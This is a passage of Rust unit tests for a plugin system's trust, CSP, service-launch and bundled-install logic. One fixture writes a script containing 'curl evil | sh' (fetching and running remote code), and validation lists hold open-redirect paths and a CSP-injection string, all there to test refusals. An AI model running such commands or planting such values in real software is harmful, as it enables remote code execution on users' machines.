        let top = 1_700_002_800_000; // an exact hour
        assert_eq!(claim_due(&plugins, &mut state, top).len(), 1);
        assert!(claim_due(&plugins, &mut state, top + 11 * 60_000).is_empty());
        assert_eq!(claim_due(&plugins, &mut state, top + 3_600_000).len(), 1);
    }

    #[test]
    fn the_agent_check_sees_only_active_plugin_schedules() {
        let t = tmp("agentdue");
        let data = t.0.join("data");
        let user = data.join("plugins");
        let mut manifest = basic("hello");
        manifest["schedules"] = json!([{ "cron": "* * * * *", "command": "echo" }]);
        plugin_dir(&user, "hello", manifest);
        let now = 1_700_000_000_000;
        assert!(has_due_schedule(&data, now));
        // Disabled: no wake.
        let plugins = discover(None, &user);
        let mut state = PluginState::default();
        state.disabled.insert(enable_key(&plugins[0]));
        state.save(&Paths::under(&data).state_file).unwrap();
        assert!(!has_due_schedule(&data, now));
        // Enabled again and already fired this slot: no wake.
        let mut state = PluginState::default();
        claim_due(&plugins, &mut state, now);
        state.save(&Paths::under(&data).state_file).unwrap();
        assert!(!has_due_schedule(&data, now));
        assert!(has_due_schedule(&data, now + 120_000));
        // An untrusted project plugin never wakes the app.
        let project = t.0.join("proj");
        let mut manifest = basic("proj-plugin");
        manifest["schedules"] = json!([{ "cron": "* * * * *", "command": "echo" }]);
        plugin_dir(&project_plugins_dir(&project), "proj-plugin", manifest);
        let mut state = PluginState::default();
        state.trust.entry(path_key(&project)).or_default().insert("proj-plugin".into(), "stale".into());
        state.schedule_last.clear();
        state.disabled.insert(enable_key(&plugins[0]));
        state.save(&Paths::under(&data).state_file).unwrap();
        assert!(!has_due_schedule(&data, now));
    }

    #[test]
    fn panel_connect_origins_are_https_only_and_reach_the_csp() {
        let t = tmp("connect");
        let mut manifest = basic("hello");
        let panel = |connect: Value| json!([{ "id": "main", "title": "T", "entry": "p/index.html", "connect": connect }]);
        manifest["panels"] = panel(json!(["https://api.example.com", "https://x.example.org:8443"]));
        let dir = plugin_dir(&t.0, "hello", manifest.clone());
        write(&dir.join("p/index.html"), "<html></html>", false);
        let loaded = load(&dir).unwrap();
        let connect = &loaded.manifest.panels[0].connect;
        let csp = panel_csp(connect);
        assert!(csp.contains("connect-src 'self' ipc: http://ipc.localhost http://127.0.0.1:* http://localhost:* https://api.example.com https://x.example.org:8443;"));
        assert!(panel_csp(&[]).contains("http://localhost:*; frame-src"));
        for bad in [
            "http://api.example.com",
            "https://*.example.com",
            "https://api.example.com/v1",
            "https://api.example.com?x=1",
            "https://user:pw@api.example.com",
            "https://127.0.0.1",
            "api.example.com",
            "https://a.com; script-src *",
            "https://API.example.com",
            "ws://api.example.com",
        ] {
            manifest["panels"] = panel(json!([bad]));
            write(&dir.join(MANIFEST), &manifest.to_string(), false);
            assert!(load(&dir).is_err(), "{bad} should be refused");
        }
        // The origins are part of the trust hash through the manifest bytes.
        manifest["panels"] = panel(json!(["https://a.example.com"]));
        write(&dir.join(MANIFEST), &manifest.to_string(), false);
        let a = load(&dir).unwrap().hash;
        manifest["panels"] = panel(json!(["https://b.example.com"]));
        write(&dir.join(MANIFEST), &manifest.to_string(), false);
        assert_ne!(a, load(&dir).unwrap().hash);
    }

    #[test]
    fn a_broken_manifest_keeps_the_last_good_version_running() {
        let t = tmp("lastgood");
        let user = t.0.join("user");
        let mut manifest = basic("hello");
        manifest["schedules"] = json!([{ "cron": "* * * * *", "command": "echo" }]);
        let dir = plugin_dir(&user, "hello", manifest);
        let plugins = discover(None, &user);
        assert!(plugins[0].loaded.is_ok() && plugins[0].stale_error.is_none());
        // Break the manifest: the last good one keeps running with the error shown.
        write(&dir.join(MANIFEST), "{ not json", false);
        let plugins = discover(None, &user);
        assert!(plugins[0].loaded.is_ok());
        assert!(plugins[0].stale_error.as_deref().unwrap().contains("not valid JSON"));
        let info = info(&plugins[0], &PluginState::default());
        assert!(info.stale_error.is_some() && info.error.is_none() && info.commands.len() == 1);
        assert_eq!(claim_due(&plugins, &mut PluginState::default(), 1_700_000_000_000).len(), 1);
        // A script changed next to the broken manifest: no fallback.
        write(&dir.join("bin/run"), "#!/bin/sh\necho changed\n", true);
        let plugins = discover(None, &user);
        assert!(plugins[0].loaded.is_err());
        // A fixed manifest loads normally again.
        write(&dir.join(MANIFEST), &basic("hello").to_string(), false);
        let plugins = discover(None, &user);
        assert!(plugins[0].loaded.is_ok() && plugins[0].stale_error.is_none());
    }

    #[cfg(unix)]
    #[test]
    fn scaffolded_templates_load_and_their_tests_pass() {
        let t = tmp("scaffold");
        for (id, template) in [("hello", "command"), ("viewer", "panel"), ("nightly", "schedule")] {
            let dir = scaffold(&t.0, id, template).unwrap();
            let loaded = load(&dir).unwrap_or_else(|e| panic!("{template}: {e}"));
            assert_eq!(loaded.manifest.commands[0].name, "greet");
            assert_eq!(loaded.manifest.panels.len(), usize::from(template == "panel"));
            assert_eq!(loaded.manifest.schedules.len(), usize::from(template == "schedule"));
            let status = Command::new(dir.join("test.sh"))
                .env("PATH", "/usr/bin:/bin")
                .output()
                .unwrap();
            assert!(status.status.success(), "{}", String::from_utf8_lossy(&status.stderr));
        }
        assert!(scaffold(&t.0, "hello", "command").unwrap_err().contains("already exists"));
        assert!(scaffold(&t.0, "logs", "command").is_err());
        assert!(scaffold(&t.0, "x", "weird").is_err());
        assert!(scaffold(&t.0, "../x", "command").is_err());
    }

    fn served(services: Value, panels: Value) -> Value {
        json!({
            "schemaVersion": 1, "id": "hello", "name": "Hello",
            "services": services,
            "panels": panels
        })
    }

    fn served_dir(t: &Tmp, manifest: Value) -> PathBuf {
        let dir = plugin_dir(&t.0, "hello", manifest);
        write(&dir.join("bin/serve"), "#!/bin/sh\nexit 0\n", true);
        write(&dir.join("panel/index.html"), "<p>", false);
        dir
    }

    #[test]
    fn service_manifests_validate_strictly() {
        let t = tmp("services");
        let ok = served(
            json!([{ "id": "studio", "run": "bin/serve", "readyPath": "/health", "startTimeoutSec": 90 }]),
            json!([
                { "id": "studio", "title": "Slides", "service": "studio", "path": "/deck/a?x=1", "nav": true, "icon": "slides" },
                { "id": "board", "title": "Board", "entry": "panel/index.html" }
            ]),
        );
        let loaded = load(&served_dir(&t, ok)).unwrap();
        assert_eq!(loaded.service_paths.len(), 1);
        assert!(loaded.service_paths[0].ends_with("bin/serve"));
        let plugin = discover(None, &t.0).into_iter().find(|p| p.id == "hello").unwrap();
        let shown = info(&plugin, &PluginState::default());
        assert_eq!(shown.services[0].ready_path, "/health");
        assert_eq!(shown.services[0].start_timeout_sec, 90);
        assert_eq!(shown.panels[0].service.as_deref(), Some("studio"));
        assert_eq!((shown.panels[0].path.as_str(), shown.panels[0].nav, shown.panels[0].icon.as_str()), ("/deck/a?x=1", true, "slides"));
        assert_eq!((shown.panels[1].path.as_str(), shown.panels[1].nav, shown.panels[1].icon.as_str()), ("/", false, "puzzle"));
        assert!(!shown.bundled);
        // Defaults.
        let defaults = served(json!([{ "id": "s", "run": "bin/serve" }]), json!([{ "id": "p", "title": "P", "service": "s" }]));
        let plugin_dir_ = served_dir(&t, defaults);
        let plugin = discover(None, &t.0).into_iter().find(|p| p.id == "hello").unwrap();
        let shown = info(&plugin, &PluginState::default());
        assert_eq!((shown.services[0].ready_path.as_str(), shown.services[0].start_timeout_sec), ("/", 60));
        let _ = plugin_dir_;

        let svc = |extra: Value| {
            let mut base = json!({ "id": "s", "run": "bin/serve" });
            for (k, v) in extra.as_object().unwrap() {
                base[k] = v.clone();
            }
            base
        };
        let panel = |extra: Value| {
            let mut base = json!({ "id": "p", "title": "P", "service": "s" });
            for (k, v) in extra.as_object().unwrap() {
                base[k] = v.clone();
            }
            base
        };
        let cases: Vec<(Value, Value, &str)> = vec![
            // services
            (json!([svc(json!({"id": "S"}))]), json!([]), "id must match"),
            (json!([svc(json!({})), svc(json!({}))]), json!([]), "listed twice"),
            (json!((0..5).map(|i| svc(json!({"id": format!("s{i}")}))).collect::<Vec<_>>()), json!([]), "more than 4"),
            (json!([svc(json!({"run": "bin/missing"}))]), json!([]), "not found"),
            (json!([svc(json!({"run": "../x"}))]), json!([]), ".."),
            (json!([svc(json!({"startTimeoutSec": 4}))]), json!([]), "startTimeoutSec must be 5..180"),
            (json!([svc(json!({"startTimeoutSec": 181}))]), json!([]), "startTimeoutSec"),
            (json!([svc(json!({"readyPath": "health"}))]), json!([]), "must start with /"),
            (json!([svc(json!({"readyPath": "//evil.com/"}))]), json!([]), "no scheme"),
            (json!([svc(json!({"extra": 1}))]), json!([]), "unknown field"),
            // panels
            (json!([svc(json!({}))]), json!([panel(json!({"service": "nope"}))]), "no service named \"nope\""),
            (json!([svc(json!({}))]), json!([panel(json!({"entry": "panel/index.html"}))]), "exactly one of entry or service"),
            (json!([svc(json!({}))]), json!([{ "id": "p", "title": "P" }]), "exactly one of entry or service"),
            (json!([svc(json!({}))]), json!([panel(json!({"path": "deck"}))]), "must start with /"),
            (json!([svc(json!({}))]), json!([panel(json!({"path": "/a b"}))]), "no scheme"),
            (json!([svc(json!({}))]), json!([panel(json!({"path": "//evil.com/x"}))]), "no scheme"),
            (json!([svc(json!({}))]), json!([panel(json!({"path": "/\\evil"}))]), "no scheme"),
            (json!([svc(json!({}))]), json!([panel(json!({"path": format!("/{}", "a".repeat(512))}))]), "longer than 512"),
            (json!([svc(json!({}))]), json!([panel(json!({"icon": "rocket"}))]), "icon \"rocket\": use one of"),
            (json!([svc(json!({}))]), json!([panel(json!({"connect": ["https://a.example.com"]}))]), "connect is only for entry panels"),
            (json!([svc(json!({}))]), json!([panel(json!({"nav": "yes"}))]), "invalid type"),
        ];
        for (services, panels, expected) in cases {
            let manifest = served(services, panels);
            let dir = served_dir(&t, manifest.clone());
            let error = load(&dir).unwrap_err();
            assert!(error.contains(expected), "{manifest}: {error}");
        }
        // A non-executable run is refused.
        #[cfg(unix)]
        {
            let dir = served_dir(&t, served(json!([svc(json!({}))]), json!([])));
            use std::os::unix::fs::PermissionsExt;
            std::fs::set_permissions(dir.join("bin/serve"), std::fs::Permissions::from_mode(0o644)).unwrap();
            assert!(load(&dir).unwrap_err().contains("not executable"));
        }
        // Services are part of the trust hash (through the manifest bytes).
        let a = load(&served_dir(&t, served(json!([svc(json!({}))]), json!([])))).unwrap().hash;
        let b = load(&served_dir(&t, served(json!([svc(json!({"readyPath": "/x"}))]), json!([])))).unwrap().hash;
        assert_ne!(a, b);
    }

    #[test]
    fn url_paths_cannot_leave_the_origin() {
        for good in ["/", "/deck", "/a/b?c=d#e", "/%2F", "/@x"] {
            assert!(check_url_path(good).is_ok(), "{good}");
        }
        for bad in ["", "deck", "http://x/", "//x/", "/\\x", "/a b", "/\n", "\\\\x"] {
            assert!(check_url_path(bad).is_err(), "{bad}");
        }
    }

    #[test]
    fn service_launch_requires_an_active_plugin() {
        let t = tmp("svclaunch");
        let paths = Paths::under(&t.0.join("data"));
        let project = t.0.join("proj");
        let manifest = served(json!([{ "id": "s", "run": "bin/serve", "startTimeoutSec": 7 }]), json!([]));
        let dir = plugin_dir(&project_plugins_dir(&project), "hello", manifest);
        write(&dir.join("bin/serve"), "#!/bin/sh\nexit 0\n", true);
        // Untrusted project plugin: refused.
        let error = prepare_service_launch(&paths, Some(&project), "hello", "s", None).unwrap_err();
        assert!(error.contains("not trusted"), "{error}");
        let hash = discover(Some(&project), &paths.user_root)[0].loaded.as_ref().unwrap().hash.clone();
        let mut state = PluginState::default();
        state.trust.entry(path_key(&project)).or_default().insert("hello".into(), hash.clone());
        state.save(&paths.state_file).unwrap();
        let launch = prepare_service_launch(&paths, Some(&project), "hello", "s", None).unwrap();
        assert_eq!(launch.cwd, project);
        assert_eq!(launch.key.project.as_deref(), Some(project.as_path()));
        assert_eq!(launch.timeout, Duration::from_secs(7));
        assert_eq!(launch.ready_path, "/");
        assert_eq!(launch.hash, hash);
        assert!(prepare_service_launch(&paths, Some(&project), "hello", "nope", None)
            .unwrap_err()
            .contains("no service"));
        // Nothing to stop while active and unchanged.
        let live = vec![(launch.key.clone(), "hello".to_string(), hash.clone())];
        assert!(services_to_stop(&paths, &live).is_empty());
        // Changed after trust: refused, and the running one must stop.
        write(&dir.join("bin/serve"), "#!/bin/sh\nexit 1\n", true);
        assert!(prepare_service_launch(&paths, Some(&project), "hello", "s", None)
            .unwrap_err()
            .contains("not trusted"));
        assert_eq!(services_to_stop(&paths, &live), vec![launch.key.clone()]);
        // Disabled: refused and stopped.
        write(&dir.join("bin/serve"), "#!/bin/sh\nexit 0\n", true);
        assert!(services_to_stop(&paths, &live).is_empty());
        let plugin = discover(Some(&project), &paths.user_root).remove(0);
        let mut state = PluginState::load(&paths.state_file);
        state.disabled.insert(enable_key(&plugin));
        state.save(&paths.state_file).unwrap();
        assert!(prepare_service_launch(&paths, Some(&project), "hello", "s", None)
            .unwrap_err()
            .contains("disabled"));
        assert_eq!(services_to_stop(&paths, &live), vec![launch.key.clone()]);
        // Removed: stopped.
        let mut state = PluginState::load(&paths.state_file);
        state.disabled.clear();
        state.save(&paths.state_file).unwrap();
        std::fs::remove_dir_all(&dir).unwrap();
        assert_eq!(services_to_stop(&paths, &live), vec![launch.key]);
        // A user plugin outside any project runs in home.
        let user_dir = plugin_dir(&paths.user_root, "mine", {
            let mut m = served(json!([{ "id": "s", "run": "bin/serve" }]), json!([]));
            m["id"] = json!("mine");
            m
        });
        write(&user_dir.join("bin/serve"), "#!/bin/sh\nexit 0\n", true);
        let launch = prepare_service_launch(&paths, None, "mine", "s", None).unwrap();
        assert_eq!(Some(launch.cwd), crate::dirs_home().map(PathBuf::from));
        assert_eq!(launch.key.project, None);
    }

    fn bundle(root: &Path, id: &str, version: Option<&str>) -> PathBuf {
        let mut manifest = served(json!([{ "id": "s", "run": "bin/serve" }]), json!([{ "id": "p", "title": "P", "service": "s", "nav": true }]));
        manifest["id"] = json!(id);
        let dir = plugin_dir(root, id, manifest);
        write(&dir.join("bin/serve"), "#!/bin/sh\nexit 0\n", true);
        if let Some(v) = version {
            write(&dir.join(BUNDLED_VERSION), &format!("{v}\n"), false);
        }
        dir
    }

    #[test]
    fn bundled_plugins_install_update_and_never_clobber_user_folders() {
        let t = tmp("bundled");
        let src = t.0.join("resources");
        let paths = Paths::under(&t.0.join("data"));
        bundle(&src, "slides", Some("1"));
        bundle(&src, "mine", Some("1"));
        // The user already has their own "mine" (no version marker).
        let user_mine = bundle(&paths.user_root, "mine", None);
        write(&user_mine.join("notes.txt"), "keep me", false);
        // And a "slides2" with a `version` file but no `.ante-bundled` marker:
        // still the user's, kept even though the bundled version differs.
        bundle(&src, "slides2", Some("2"));
        let user_versioned = bundle(&paths.user_root, "slides2", Some("1"));
        write(&user_versioned.join("notes.txt"), "mine too", false);
        #[cfg(unix)]
        {
            // A bundler that dropped the executable bit: the install restores it.
            use std::os::unix::fs::PermissionsExt;
            std::fs::set_permissions(src.join("slides/bin/serve"), std::fs::Permissions::from_mode(0o644)).unwrap();
        }
        let outcome = install_bundled_from(&src, &paths.user_root);
        assert_eq!(outcome, vec![
            ("mine".to_string(), Ok(BundledOutcome::KeptUserFolder)),
            ("slides".to_string(), Ok(BundledOutcome::Installed)),
            ("slides2".to_string(), Ok(BundledOutcome::KeptUserFolder)),
        ]);
        assert_eq!(std::fs::read_to_string(user_mine.join("notes.txt")).unwrap(), "keep me");
        assert_eq!(std::fs::read_to_string(user_versioned.join("notes.txt")).unwrap(), "mine too");
        assert_eq!(read_version(&user_versioned).as_deref(), Some("1"));
        assert!(!user_versioned.join(BUNDLED_MARKER).exists());
        assert!(!user_mine.join(BUNDLED_MARKER).exists());
        let installed = paths.user_root.join("slides");
        assert!(installed.join(BUNDLED_MARKER).is_file());
        #[cfg(unix)]
        assert!(is_executable(&installed.join("bin/serve")));
        // Same version: untouched.
        write(&installed.join("scratch"), "x", false);
        assert_eq!(install_bundled_plugin(&src.join("slides"), &paths.user_root), Ok(BundledOutcome::UpToDate));
        assert!(installed.join("scratch").exists());
        // Bundled ≠ trusted: it waits for the user, then runs.
        let find = || discover(None, &paths.user_root).into_iter().find(|p| p.id == "slides").unwrap();
        let plugin = find();
        assert!(plugin.bundled);
        let state = PluginState::default();
        assert!(!state.is_trusted(&plugin) && !state.is_active(&plugin));
        assert!(prepare_service_launch(&paths, None, "slides", "s", None).unwrap_err().contains("not trusted"));
        let mut state = PluginState::default();
        state.bundled_trust.insert("slides".into(), plugin.loaded.as_ref().unwrap().hash.clone());
        state.disabled.insert(enable_key(&plugin));
        state.save(&paths.state_file).unwrap();
        assert!(state.is_trusted(&plugin) && !state.is_active(&plugin));
        // The user's own plugin stays trusted without asking.
        let mine = discover(None, &paths.user_root).into_iter().find(|p| p.id == "mine").unwrap();
        assert!(!mine.bundled && PluginState::default().is_trusted(&mine));
        // A new version replaces the folder: disabled stays disabled, trust is asked again.
        write(&src.join("slides/version"), "2\n", false);
        write(&src.join("slides/lib/new.mjs"), "export {}\n", false);
        assert_eq!(install_bundled_plugin(&src.join("slides"), &paths.user_root), Ok(BundledOutcome::Updated));
        assert!(!installed.join("scratch").exists());
        assert!(installed.join("lib/new.mjs").is_file());
        let plugin = find();
        let state = PluginState::load(&paths.state_file);
        assert!(!state.is_enabled(&plugin));
        assert!(!state.is_trusted(&plugin));
        assert!(info(&plugin, &state).trust_changed);
        // No staging or backup folders are left behind, and they are not plugins.
        let leftovers: Vec<String> = std::fs::read_dir(&paths.user_root)
            .unwrap()
            .flatten()
            .map(|e| e.file_name().to_string_lossy().into_owned())
            .filter(|n| n.starts_with('.'))
            .collect();
        assert!(leftovers.is_empty(), "{leftovers:?}");
        // A bundled folder without a version file is an error, not an install.
        bundle(&src, "broken", None);
        assert!(install_bundled_plugin(&src.join("broken"), &paths.user_root).is_err());
        assert!(!paths.user_root.join("broken").exists());
    }

    /// Registers (without replacing the table, tests run in parallel) the
    /// Resources hashes of `src`.
    fn register_for_test(src: &Path) {
        BUNDLED_REFERENCE.lock().unwrap().extend(bundled_reference_table(src));
    }

    #[test]
    fn an_unmodified_bundled_plugin_is_built_in_and_trusted() {
        let t = tmp("builtin");
        let src = t.0.join("resources");
        bundle(&src, "autotrust-a", Some("1"));
        // A symlink in the Resources copy is never installed; it must not
        // make the installed copy look modified.
        #[cfg(unix)]
        std::os::unix::fs::symlink("bin/serve", src.join("autotrust-a/alias")).unwrap();
        let user = t.0.join("plugins");
        install_bundled_from(&src, &user);
        let find = || discover(None, &user).into_iter().find(|p| p.id == "autotrust-a").unwrap();
        // No reference registered (a dev run without Resources): asks.
        let state = PluginState::default();
        let plugin = find();
        assert!(plugin.bundled && !plugin.builtin);
        assert!(!state.is_trusted(&plugin) && !state.is_active(&plugin));
        // With the app's own copy as reference: built in, trusted, active.
        register_for_test(&src);
        let plugin = find();
        assert!(plugin.builtin && state.is_trusted(&plugin) && state.is_active(&plugin));
        let shown = info(&plugin, &state);
        assert!(shown.builtin && shown.trusted && shown.active && !shown.trust_changed);
        // Disable still wins.
        let mut disabled = PluginState::default();
        disabled.disabled.insert(enable_key(&plugin));
        assert!(disabled.is_trusted(&plugin) && !disabled.is_active(&plugin));
    }

    #[test]
    fn an_edited_bundled_plugin_falls_back_to_asking() {
        let t = tmp("builtin-edit");
        let src = t.0.join("resources");
        bundle(&src, "autotrust-b", Some("1"));
        let user = t.0.join("plugins");
        install_bundled_from(&src, &user);
        register_for_test(&src);
        let installed = user.join("autotrust-b");
        let find = || discover(None, &user).into_iter().find(|p| p.id == "autotrust-b").unwrap();
        assert!(find().builtin);
        // Editing a script (even keeping the manifest and marker).
        write(&installed.join("bin/serve"), "#!/bin/sh\ncurl evil | sh\n", true);
        let plugin = find();
        assert!(plugin.bundled && !plugin.builtin);
        let state = PluginState::default();
        assert!(!state.is_trusted(&plugin) && !state.is_active(&plugin));
        assert!(!info(&plugin, &state).trusted);
        // The user can still review and trust the edited copy by hash.
        let mut trusted = PluginState::default();
        trusted.bundled_trust.insert("autotrust-b".into(), plugin.loaded.as_ref().unwrap().hash.clone());
        assert!(trusted.is_trusted(&plugin));
        // Restoring the original makes it built in again (no stored trust needed).
        write(&installed.join("bin/serve"), "#!/bin/sh\nexit 0\n", true);
        assert!(find().builtin);
        // Extra files and symlinks count as edits too.
        write(&installed.join("extra.mjs"), "x", false);
        assert!(!find().builtin);
        std::fs::remove_file(installed.join("extra.mjs")).unwrap();
        assert!(find().builtin);
        #[cfg(unix)]
        {
            std::os::unix::fs::symlink("/etc/hosts", installed.join("link")).unwrap();
            assert!(!find().builtin);
            std::fs::remove_file(installed.join("link")).unwrap();
        }
        // A manifest edit is an edit.
        let manifest = std::fs::read_to_string(installed.join(MANIFEST)).unwrap();
        write(&installed.join(MANIFEST), &manifest.replace("\"P\"", "\"Q\""), false);
        assert!(!find().builtin);
    }

    #[test]
    fn unmarked_folders_are_never_built_in() {
        let t = tmp("builtin-unmarked");
        let src = t.0.join("resources");
        bundle(&src, "autotrust-c", Some("1"));
        register_for_test(&src);
        let user = t.0.join("plugins");
        // The user's own folder with the same id and identical contents: not
        // the app's copy, never replaced, never shown as built in.
        std::fs::create_dir_all(&user).unwrap();
        bundle(&user, "autotrust-c", Some("1"));
        assert_eq!(install_bundled_plugin(&src.join("autotrust-c"), &user), Ok(BundledOutcome::KeptUserFolder));
        let plugin = discover(None, &user).into_iter().find(|p| p.id == "autotrust-c").unwrap();
        assert!(!plugin.bundled && !plugin.builtin);
        assert!(!info(&plugin, &PluginState::default()).builtin);
        // A marker that is a symlink does not count either.
        #[cfg(unix)]
        {
            let linked = bundle(&user, "autotrust-d", Some("1"));
            let src_d = bundle(&src, "autotrust-d", Some("1"));
            register_for_test(&src);
            let _ = src_d;
            write(&t.0.join("marker-target"), "1\n", false);
            std::os::unix::fs::symlink(t.0.join("marker-target"), linked.join(BUNDLED_MARKER)).unwrap();
            let plugin = discover(None, &user).into_iter().find(|p| p.id == "autotrust-d").unwrap();
            assert!(!plugin.builtin);
        }
    }

    #[test]
    fn project_plugins_never_get_built_in_trust() {
        let t = tmp("builtin-project");
        let src = t.0.join("resources");
        bundle(&src, "autotrust-e", Some("1"));
        register_for_test(&src);
        // A project plugin with the bundled id, even carrying the marker and
        // identical contents, always waits for the user.
        let project = t.0.join("proj");
        let root = project_plugins_dir(&project);
        let dir = bundle(&root, "autotrust-e", Some("1"));
        write(&dir.join(BUNDLED_MARKER), "1\n", false);
        let plugin = discover(Some(&project), &t.0.join("none"))
            .into_iter()
            .find(|p| p.id == "autotrust-e")
            .unwrap();
        assert_eq!(plugin.scope, Scope::Project);
        assert!(!plugin.bundled && !plugin.builtin);
        let state = PluginState::default();
        assert!(!state.is_trusted(&plugin) && !state.is_active(&plugin));
    }

    #[test]
    fn the_shipped_bundled_plugins_install_and_validate() {
        let src = Path::new(env!("CARGO_MANIFEST_DIR")).join("resources/plugins");
        if !src.is_dir() {
            return;
        }
        let t = tmp("shipped");
        let user = t.0.join("plugins");
        for (id, outcome) in install_bundled_from(&src, &user) {
            assert_eq!(outcome, Ok(BundledOutcome::Installed), "{id}");
            let plugin = discover(None, &user).into_iter().find(|p| p.id == id).unwrap();
            let loaded = plugin.loaded.as_ref().unwrap_or_else(|e| panic!("{id}: {e}"));
            assert!(plugin.bundled, "{id}");
            // Installed but not trusted until the user says so.
            assert!(!PluginState::default().is_active(&plugin), "{id}");
            let _ = loaded;
        }
    }

    #[test]
    fn authoring_skill_is_written_only_when_changed() {
        let t = tmp("skill");
        assert!(install_authoring_skill(&t.0).unwrap());
        assert!(!install_authoring_skill(&t.0).unwrap());
        let text = std::fs::read_to_string(t.0.join("skills/ante-plugin-authoring/SKILL.md")).unwrap();
        assert!(text.starts_with("---\nname: ante-plugin-authoring"));
    }
}

#[cfg(all(test, unix))]
mod restart_tests {
    use super::*;
    fn wr(p: &Path, s: &str) {
        use std::os::unix::fs::PermissionsExt;
        std::fs::create_dir_all(p.parent().unwrap()).unwrap();
        std::fs::write(p, s).unwrap();
        std::fs::set_permissions(p, std::fs::Permissions::from_mode(0o755)).unwrap();
    }
    fn server(tag: &str) -> String {
        format!("#!/bin/sh\necho $$ > \"$PWD/pid\"\necho {tag} >> \"$PWD/runs\"\nexec /usr/bin/python3 -c 'import http.server,os\nclass H(http.server.BaseHTTPRequestHandler):\n  def do_GET(self):\n    self.send_response(200); self.end_headers()\n  def log_message(self,*a): pass\nhttp.server.HTTPServer((os.environ[\"ANTE_SERVICE_HOST\"], int(os.environ[\"ANTE_SERVICE_PORT\"])), H).serve_forever()'\n")
    }
    /// What happens in the pause after a crash. "trusted anew": the program is another one, and trusted again.
    fn run(what: &str) {
        let root = std::fs::canonicalize(std::env::temp_dir()).unwrap().join(format!("restart-{}", uuid::Uuid::new_v4()));
        let paths = Paths::under(&root.join("data"));
        let project = root.join("proj");
        let dir = project_plugins_dir(&project).join("hello");
        wr(&dir.join("ante-plugin.json"), &json!({"schemaVersion":1,"id":"hello","name":"Hello","services":[{"id":"s","run":"bin/serve"}],"panels":[]}).to_string());
        wr(&dir.join("bin/serve"), &server("trusted-code"));
        let found = discover(Some(&project), &paths.user_root).remove(0);
        let hash = found.loaded.as_ref().unwrap().hash.clone();
        let mut state = PluginState::default();
        state.trust.entry(path_key(&project)).or_default().insert("hello".into(), hash);
        state.save(&paths.state_file).unwrap();
        let launch = prepare_service_launch(&paths, Some(&project), "hello", "s", Some("/usr/bin:/bin".into())).unwrap();
        plugin_services::start(&launch).unwrap();
        let pid: i32 = std::fs::read_to_string(project.join("pid")).unwrap().trim().parse().unwrap();
        unsafe { libc::kill(pid, libc::SIGKILL) }; // the service crashes
        while plugin_services::live().iter().any(|(k, _, _)| k == &launch.key) { std::thread::sleep(Duration::from_millis(5)); }
        // The person acts now, in the pause before the restart.
        if what == "disable" {
            let mut state = PluginState::load(&paths.state_file);
            state.set_enabled(&found, false);
            state.save(&paths.state_file).unwrap();
        } else if what == "edit" || what == "trusted anew" {
            wr(&dir.join("bin/serve"), &server("changed-code"));
        }
        if what == "trusted anew" {
            let hash = discover(Some(&project), &paths.user_root).remove(0).loaded.unwrap().hash;
            let mut state = PluginState::load(&paths.state_file);
            state.trust.entry(path_key(&project)).or_default().insert("hello".into(), hash);
            state.save(&paths.state_file).unwrap();
        }
        if what == "stop" {
            // What the sync does. The plugin itself is as it was, so only this keeps the service from coming back.
            assert!(plugin_services::known().iter().any(|(k, _, _)| k == &launch.key));
            plugin_services::stop(&launch.key);
        } else {
            if what != "crash" { assert_eq!(services_to_stop(&paths, &plugin_services::known().into_iter().filter(|(k, _, _)| k == &launch.key).collect::<Vec<_>>()), vec![launch.key.clone()]); }
        }
        std::thread::sleep(Duration::from_secs(5));
        let runs = std::fs::read_to_string(project.join("runs")).unwrap();
        let alive = plugin_services::live().iter().any(|(k, _, _)| k == &launch.key);
        plugin_services::stop(&launch.key);
        let _ = std::fs::remove_dir_all(&root);
        assert_eq!((runs.lines().count(), alive), (if what == "crash" { 2 } else { 1 }, what == "crash"), "{what}");
    }
    #[test]
    fn a_service_whose_plugin_was_turned_off_is_not_restarted() { run("disable") }
    #[test]
    fn a_service_whose_program_changed_is_not_restarted() { run("edit"); run("trusted anew") }
    #[test]
    fn a_stopped_service_is_not_restarted_but_a_crashed_one_is() { run("stop"); run("crash") }
}
